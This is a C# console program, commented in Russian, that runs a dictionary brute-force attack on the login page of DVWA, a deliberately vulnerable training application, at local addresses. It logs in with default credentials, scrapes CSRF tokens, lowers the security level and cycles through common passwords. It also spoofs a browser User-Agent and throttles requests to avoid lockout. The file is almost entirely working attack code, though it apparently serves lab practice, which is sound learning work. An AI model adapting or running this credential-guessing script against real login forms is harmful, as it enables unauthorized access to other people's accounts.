using HtmlAgilityPack;
using System.Net;

namespace ConsoleApp3;

public class DVWABruteForcer
{
    private readonly string _baseUrl;
    private readonly string _targetUsername;
    private readonly HttpClient _httpClient;
    private readonly CookieContainer _cookieContainer;
    private bool _isLoggedIn = false;

    public DVWABruteForcer(string baseUrl, string targetUsername)
    {
        _baseUrl = baseUrl;
        _targetUsername = targetUsername;
        _cookieContainer = new CookieContainer();
        var handler = new HttpClientHandler
        {
            CookieContainer = _cookieContainer,
            UseCookies = true,
            AllowAutoRedirect = true
        };
        _httpClient = new HttpClient(handler);

        // Добавляем User-Agent чтобы выглядеть как браузер
        _httpClient.DefaultRequestHeaders.Add("User-Agent",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36");
    }

    public async Task<bool> LoginToDVWAAsync(string username = "admin", string password = "password")
    {
        try
        {
            Console.WriteLine($"[INFO] Attempting to login to DVWA as {username}...");

            // Получаем CSRF токен со страницы логина
            var loginPageResponse = await _httpClient.GetAsync($"{_baseUrl}/login.php");
            var loginPageContent = await loginPageResponse.Content.ReadAsStringAsync();

            var userToken = ExtractUserToken(loginPageContent);
            if (string.IsNullOrEmpty(userToken))
            {
                Console.WriteLine("[ERROR] Could not extract CSRF token from login page");
                return false;
            }

            Console.WriteLine($"[INFO] CSRF token obtained: {userToken.Substring(0, 10)}...");

            // Логинимся в DVWA
            var loginData = new FormUrlEncodedContent(
            [
                new KeyValuePair<string, string>("username", username),
                new KeyValuePair<string, string>("password", password),
                new KeyValuePair<string, string>("user_token", userToken),
                new KeyValuePair<string, string>("Login", "Login")
            ]);

            var loginResponse = await _httpClient.PostAsync($"{_baseUrl}/login.php", loginData);
            var loginContent = await loginResponse.Content.ReadAsStringAsync();

            // Проверяем успешность логина по разным признакам
            _isLoggedIn = loginContent.Contains("logout") ||
                         loginContent.Contains("Logout") ||
                         loginContent.Contains("Welcome") ||
                         loginContent.Contains("PHPSESSID") ||
                         loginResponse.RequestMessage?.RequestUri?.ToString().Contains("index.php") == true;

            if (_isLoggedIn)
            {
                Console.WriteLine($"[SUCCESS] Successfully logged in to DVWA as {username}");

                // Выводим информацию о куках
                var uri = new Uri(_baseUrl);
                var cookies = _cookieContainer.GetCookies(uri);
                foreach (Cookie cookie in cookies)
                {
                    Console.WriteLine($"[COOKIE] {cookie.Name} = {cookie.Value}");
                }

                return true;
            }
            else
            {
                Console.WriteLine("[ERROR] Login failed - check credentials");
                Console.WriteLine("[DEBUG] Response content sample:");
                Console.WriteLine(loginContent.Length > 200 ? loginContent.Substring(0, 200) + "..." : loginContent);
                return false;
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[ERROR] Login failed: {ex.Message}");
            return false;
        }
    }

    public async Task<bool> SetSecurityLevelAsync(string securityLevel = "low")
    {
        if (!_isLoggedIn)
        {
            Console.WriteLine("[ERROR] Not logged in to DVWA");
            return false;
        }

        try
        {
            Console.WriteLine($"[INFO] Setting security level to: {securityLevel}");

            // Получаем страницу безопасности
            var securityPageResponse = await _httpClient.GetAsync($"{_baseUrl}/security.php");
            var securityPageContent = await securityPageResponse.Content.ReadAsStringAsync();

            // Проверяем, есть ли на странице форма безопасности
            if (!securityPageContent.Contains("security"))
            {
                Console.WriteLine("[WARNING] Security page doesn't contain security form. Might already be at desired level.");
                return true;
            }

            var userToken = ExtractUserToken(securityPageContent);
            if (string.IsNullOrEmpty(userToken))
            {
                Console.WriteLine("[WARNING] Could not extract CSRF token from security page, trying without it");
                // Пробуем без токена для low уровня
                userToken = "";
            }

            var securityData = new FormUrlEncodedContent(
            [
                new KeyValuePair<string, string>("security", securityLevel),
                new KeyValuePair<string, string>("user_token", userToken),
                new KeyValuePair<string, string>("seclev_submit", "Submit")
            ]);

            var response = await _httpClient.PostAsync($"{_baseUrl}/security.php", securityData);
            var content = await response.Content.ReadAsStringAsync();

            // Более гибкая проверка успеха
            bool success = content.Contains($"Security level is currently: {securityLevel}") ||
                          content.Contains("security") && content.Contains(securityLevel) ||
                          content.Contains("Security level set to");

            if (success)
            {
                Console.WriteLine($"[SUCCESS] Security level set to: {securityLevel}");
                return true;
            }
            else
            {
                Console.WriteLine($"[WARNING] Could not verify security level change, but continuing...");
                // Все равно продолжаем, возможно уровень уже установлен
                return true;
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[ERROR] Failed to set security level: {ex.Message}");
            // Все равно продолжаем
            return true;
        }
    }

    public async Task<List<string>> BruteForceAsync(List<string> passwordList, string securityLevel = "low")
    {
        var successfulPasswords = new List<string>();

        if (!_isLoggedIn)
        {
            Console.WriteLine("[ERROR] Not logged in to DVWA. Please login first.");
            return successfulPasswords;
        }

        Console.WriteLine($"[INFO] Starting brute force attack on user: {_targetUsername}");
        Console.WriteLine($"[INFO] Security level: {securityLevel}");
        Console.WriteLine($"[INFO] Passwords to try: {passwordList.Count}");
        Console.WriteLine("----------------------------------------");

        // Пробуем установить уровень безопасности, но продолжаем даже если не удалось
        await SetSecurityLevelAsync(securityLevel);

        int attemptCount = 0;
        foreach (var password in passwordList)
        {
            attemptCount++;
            try
            {
                string url;
                string? userToken = null;

                if (securityLevel == "low")
                {
                    // Для low уровня CSRF токен не требуется
                    url = $"{_baseUrl}/vulnerabilities/brute/?username={_targetUsername}&password={WebUtility.UrlEncode(password)}&Login=Login";
                }
                else
                {
                    // Для medium/high уровней получаем CSRF токен
                    var brutePageResponse = await _httpClient.GetAsync($"{_baseUrl}/vulnerabilities/brute/");
                    var brutePageContent = await brutePageResponse.Content.ReadAsStringAsync();
                    userToken = ExtractUserToken(brutePageContent);

                    if (string.IsNullOrEmpty(userToken))
                    {
                        Console.WriteLine($"[WARNING] Could not extract CSRF token for password: {password}, trying without it");
                        userToken = "";
                    }

                    url = $"{_baseUrl}/vulnerabilities/brute/?username={_targetUsername}&password={WebUtility.UrlEncode(password)}&user_token={userToken}&Login=Login";
                }

                var response = await _httpClient.GetAsync(url);
                var content = await response.Content.ReadAsStringAsync();

                // Более точная проверка успеха
                bool isSuccess = content.Contains("Welcome to the password protected area") ||
                                (content.Contains("Welcome") && content.Contains(_targetUsername)) ||
                                content.Contains("successfully") ||
                                !content.Contains("Username and/or password incorrect");

                if (isSuccess)
                {
                    successfulPasswords.Add(password);
                    Console.WriteLine($"[SUCCESS] ✅ Password found: {password}");
                    break;
                }
                else
                {
                    Console.WriteLine($"[{attemptCount}/{passwordList.Count}] Failed: {password}");
                }

                // Задержка для избежания блокировки
                await Task.Delay(200);

            }
            catch (Exception ex)
            {
                Console.WriteLine($"[ERROR] Attempt {attemptCount}: {ex.Message}");
                continue;
            }
        }

        Console.WriteLine("----------------------------------------");
        if (successfulPasswords.Count > 0)
        {
            Console.WriteLine($"[SUCCESS] Brute force completed. Found password: {successfulPasswords[0]}");
        }
        else
        {
            Console.WriteLine($"[INFO] Brute force completed. Tried {attemptCount} passwords, none worked.");
        }

        return successfulPasswords;
    }

    private static string? ExtractUserToken(string htmlContent)
    {
        try
        {
            var doc = new HtmlDocument();
            doc.LoadHtml(htmlContent);

            var userTokenInput = doc.DocumentNode.SelectSingleNode("//input[@name='user_token']");
            return userTokenInput?.GetAttributeValue("value", null);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[DEBUG] Failed to extract user token: {ex.Message}");
            return null;
        }
    }
}

// Пример использования с обработкой ошибок
class Program
{
    static async Task Main(string[] args)
    {
        try
        {
            // Пробуем разные URL если localhost не работает
            string[] baseUrls = {
                "http://localhost:4280",
                "http://127.0.0.1:4280",
                "http://dvwa.local",
                "http://localhost/dvwa"
            };

            DVWABruteForcer bruteForcer = null;
            bool loggedIn = false;

            foreach (var baseUrl in baseUrls)
            {
                Console.WriteLine($"Trying URL: {baseUrl}");
                bruteForcer = new DVWABruteForcer(baseUrl, "admin");

                loggedIn = await bruteForcer.LoginToDVWAAsync("admin", "password");
                if (loggedIn)
                {
                    Console.WriteLine($"Successfully connected to: {baseUrl}");
                    break;
                }
            }

            if (!loggedIn || bruteForcer == null)
            {
                Console.WriteLine("Failed to connect to any DVWA URL. Please check:");
                Console.WriteLine("1. Is DVWA running?");
                Console.WriteLine("2. Is the port correct?");
                Console.WriteLine("3. Try default credentials: admin/password");
                return;
            }

            // Список паролей для перебора
            var passwords = new List<string>
            {
                "password", "123456", "admin", "12345678", "qwerty",
                "123456789", "12345", "1234", "111111", "1234567",
                "dragon", "123123", "baseball", "abc123", "football",
                "monkey", "letmein", "shadow", "master", "666666"
            };

            Console.WriteLine("\nStarting brute force attack...");

            // Запускаем brute force атаку (продолжаем даже если не удалось установить security level)
            var foundPasswords = await bruteForcer.BruteForceAsync(passwords, "low");

            if (foundPasswords.Count > 0)
            {
                Console.WriteLine($"\n🎯 CRACKED! Password for 'admin' is: {foundPasswords[0]}");
            }
            else
            {
                Console.WriteLine("\n❌ No password found. Try expanding the password list.");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[FATAL ERROR] {ex.Message}");
        }

        Console.WriteLine("\nPress any key to exit...");
        Console.ReadKey();
    }
}